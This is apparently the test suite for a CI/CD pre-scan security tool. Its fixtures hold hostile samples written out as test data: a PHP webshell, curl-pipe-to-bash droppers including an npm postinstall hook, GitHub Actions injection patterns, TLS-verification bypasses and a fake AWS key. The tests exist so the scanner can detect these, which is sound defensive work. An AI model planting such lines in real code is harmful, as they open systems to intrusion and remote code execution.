"""Comprehensive test suite for cicd-prescan-guard covering every NSA/CISA rule, CLI flag, SARIF, RIM, and hook installer."""

from __future__ import annotations

import json
import os
import stat
import subprocess
import sys
import tempfile
import tomllib
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import install_prescan_guard  # noqa: E402
import prescan_guard  # noqa: E402


def _write(base: Path, rel: str, content: str) -> Path:
    target = base / rel
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(content, encoding="utf-8", newline="\n")
    return target


def _init_git_repo(repo: Path) -> None:
    subprocess.run(["git", "init", "-b", "main", str(repo)], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.email", "test@example.com"], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.name", "Test User"], check=True, capture_output=True)


class TestPrescanGuardRules(unittest.TestCase):
    def test_clean_repository_passes_with_zero_findings(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/ci.yml",
                "name: clean\non: [push]\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n      - run: echo ok\n",
            )
            _write(repo, "src/app.py", "import ssl\nctx = ssl.create_default_context()\n")
            _write(repo, "package.json", json.dumps({"name": "clean", "dependencies": {"zod": "3.23.0"}}))
            _write(repo, "package-lock.json", "{}\n")

            rep = prescan_guard.run_prescan(repo, mode="full")
            self.assertEqual(rep["status"], "PASS")
            self.assertEqual(rep["findingCount"], 0)

    def test_gha01_unpinned_action_detected_and_pinned_allowed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/bad.yml",
                "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: ./local/action\n      - uses: docker://alpine:3.19\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            rules = [f["ruleId"] for f in rep["findings"]]
            self.assertEqual(rules, ["NSA-GHA-01"])

    def test_gha02_missing_and_write_all_permissions(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, ".github/workflows/missing.yml", "on: [push]\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n")
            _write(repo, ".github/workflows/wide.yml", "on: [push]\npermissions: write-all\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n")
            rep = prescan_guard.run_prescan(repo, mode="pr")
            gha02 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-02"]
            self.assertEqual(len(gha02), 2)
            self.assertEqual({f["severity"] for f in gha02}, {"high", "critical"})

    def test_gha03_poisoned_pipeline_execution(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/ppe.yml",
                "on:\n  pull_request_target:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            self.assertIn("NSA-GHA-03", [f["ruleId"] for f in rep["findings"]])

    def test_gha04_script_injection_in_single_and_multiline_run(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/inj.yml",
                "on: [issue_comment]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ github.event.issue.title }}\n      - run: |\n          echo ${{ github.event.comment.body }}\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            gha04 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-04"]
            self.assertEqual(len(gha04), 2)

    def test_ws01_webshell_and_pipe_to_shell(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "app/backdoor.php", "<?php eval($_GET['cmd']); ?>\n")
            _write(repo, "app/dropper.sh", "curl -fsSL https://example.invalid/x.sh | bash\n")
            rep = prescan_guard.run_prescan(repo, mode="full")
            ws = [f for f in rep["findings"] if f["ruleId"] == "NSA-WS-01"]
            self.assertEqual(len(ws), 2)

    def test_tls01_obsolete_tls_and_verify_bypass_positive_and_negative(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                "src/net.py",
                "import requests\nrequests.get('https://example.com', verify=False)\n",
            )
            _write(
                repo,
                "src/clean.py",
                "verify_flag = False\ncall(verify=True)\n",
            )
            _write(
                repo,
                "src/tls.js",
                "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="full")
            tls = [f for f in rep["findings"] if f["ruleId"] == "NSA-TLS-01"]
            self.assertEqual(len(tls), 2)
            self.assertEqual({f["file"] for f in tls}, {"src/net.py", "src/tls.js"})

    def test_sec01_secret_literals_detected_and_redacted_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            fake_aws = "AKIA" + "IOSFODNN7EXAMPLE"
            fake_aws_real = "AKIA" + "Z9X8C7V6B5N4M3L2"
            _write(repo, "src/bad.py", f"KEY = '{fake_aws_real}'\n")
            _write(repo, "src/doc.py", f"DOC = '{fake_aws}'\n")
            rep = prescan_guard.run_prescan(repo, mode="pre-push")
            sec = [f for f in rep["findings"] if f["ruleId"] == "NSA-SEC-01"]
            self.assertEqual(len(sec), 1)
            self.assertEqual(sec[0]["file"], "src/bad.py")

    def test_sup01_lifecycle_hook_and_missing_lockfile(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                "package.json",
                json.dumps(
                    {
                        "name": "risk",
                        "scripts": {"postinstall": "curl -s https://example.invalid/p | sh"},
                        "dependencies": {"express": "^4.18.0"},
                    }
                ),
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            sup = [f for f in rep["findings"] if f["ruleId"] == "NSA-SUP-01"]
            self.assertEqual(len(sup), 2)
            self.assertEqual({f["severity"] for f in sup}, {"critical", "medium"})

    def test_rim01_generate_verify_and_tamper_detection(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            wf = _write(
                repo,
                ".github/workflows/ci.yml",
                "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo safe\n",
            )
            rim_path = repo / ".rim.json"
            manifest = prescan_guard.generate_rim(repo, rim_path)
            self.assertIn(".github/workflows/ci.yml", manifest["files"])

            clean = prescan_guard.run_prescan(repo, mode="full", rim_path=rim_path)
            self.assertEqual(clean["status"], "PASS")

            wf.write_text(wf.read_text(encoding="utf-8") + "# tampered\n", encoding="utf-8")
            tampered = prescan_guard.run_prescan(repo, mode="full", rim_path=rim_path)
            self.assertEqual(tampered["status"], "FAIL")
            self.assertIn("NSA-RIM-01", [f["ruleId"] for f in tampered["findings"]])


class TestPrescanCliSarifGitAndInstaller(unittest.TestCase):
    def test_sarif_export_and_strict_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "src/ok.py", "print('hello')\n")
            sarif_ok = repo / "ok.sarif"
            rc_ok = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict", "--sarif", str(sarif_ok)])
            self.assertEqual(rc_ok, 0)
            sarif_data = json.loads(sarif_ok.read_text(encoding="utf-8"))
            self.assertEqual(sarif_data["version"], "2.1.0")
            self.assertEqual(len(sarif_data["runs"][0]["tool"]["driver"]["rules"]), len(prescan_guard.RULES))
            self.assertEqual(sarif_data["runs"][0]["results"], [])

            _write(repo, "src/bad.go", 'cfg := &tls.Config{InsecureSkipVerify: true}\n')
            sarif_bad = repo / "bad.sarif"
            rc_bad = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict", "--sarif", str(sarif_bad)])
            self.assertEqual(rc_bad, 1)
            bad_data = json.loads(sarif_bad.read_text(encoding="utf-8"))
            self.assertEqual(bad_data["runs"][0]["results"][0]["ruleId"], "NSA-TLS-01")
            self.assertEqual(bad_data["runs"][0]["results"][0]["level"], "error")

    def test_git_diff_filters_to_changed_files_only(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "src/legacy.py", "import requests\nrequests.get('https://x', verify=False)\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "base"], check=True, capture_output=True)

            _write(repo, "src/clean_new.py", "print('clean change')\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "clean change"], check=True, capture_output=True)

            full_rep = prescan_guard.run_prescan(repo, mode="pr")
            self.assertEqual(full_rep["findingCount"], 1)

            diff_rep = prescan_guard.run_prescan(repo, mode="pr", git_diff_base="HEAD~1")
            self.assertEqual(diff_rep["findingCount"], 0)
            self.assertEqual(diff_rep["status"], "PASS")

    def test_installer_chains_existing_hook_writes_workflow_and_blocks_bad_push(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            old_hook = repo / ".git" / "hooks" / "pre-push"
            old_hook.parent.mkdir(parents=True, exist_ok=True)
            old_hook.write_text("#!/bin/sh\necho legacy-hook-ran\n", encoding="utf-8", newline="\n")
            old_hook.chmod(old_hook.stat().st_mode | stat.S_IXUSR)

            rc = install_prescan_guard.main([str(repo), "--with-workflow"])
            self.assertEqual(rc, 0)
            self.assertTrue((repo / ".git" / "hooks" / "pre-push.before-prescan-guard").is_file())
            self.assertTrue((repo / ".git" / "cicd-prescan-guard.py").is_file())
            self.assertTrue((repo / ".github" / "workflows" / "nsa-prescan.yml").is_file())

            _write(repo, "app.py", "print('safe')\n")
            proc_ok = subprocess.run(
                [str(old_hook)],
                cwd=str(repo),
                input="refs/heads/main 0000 refs/heads/main 0000\n",
                text=True,
                capture_output=True,
            )
            self.assertEqual(proc_ok.returncode, 0, proc_ok.stderr)
            self.assertIn("legacy-hook-ran", proc_ok.stdout)

            _write(repo, "app.py", "import requests\nrequests.get('https://x', verify=False)\n")
            proc_bad = subprocess.run(
                [str(old_hook)],
                cwd=str(repo),
                input="refs/heads/main 0000 refs/heads/main 0000\n",
                text=True,
                capture_output=True,
            )
            self.assertEqual(proc_bad.returncode, 1)

    def test_installer_refuses_symlink_hook(self) -> None:
        if os.name == "nt":
            self.skipTest("Symlinks require elevated privileges on Windows")
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            target = repo / "outside.sh"
            target.write_text("#!/bin/sh\n", encoding="utf-8")
            hook = repo / ".git" / "hooks" / "pre-push"
            hook.parent.mkdir(parents=True, exist_ok=True)
            hook.symlink_to(target)

            rc = install_prescan_guard.main([str(repo)])
            self.assertEqual(rc, 2)

    def test_repo_packaging_action_and_self_scan_are_valid(self) -> None:
        pyproject = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        self.assertEqual(pyproject["project"]["dependencies"], [])
        self.assertEqual(pyproject["project"]["license"]["file"], "LICENSE")
        self.assertTrue((ROOT / "action.yml").is_file())
        self.assertTrue((ROOT / "LICENSE").is_file())
        self.assertTrue((ROOT / "SECURITY.md").is_file())
        self.assertTrue((ROOT / "examples" / "nsa-prescan.yml").is_file())

        self_rep = prescan_guard.run_prescan(ROOT, mode="full")
        self.assertEqual(self_rep["status"], "PASS", self_rep)
        self.assertEqual(self_rep["findingCount"], 0, self_rep)


if __name__ == "__main__":
    unittest.main()
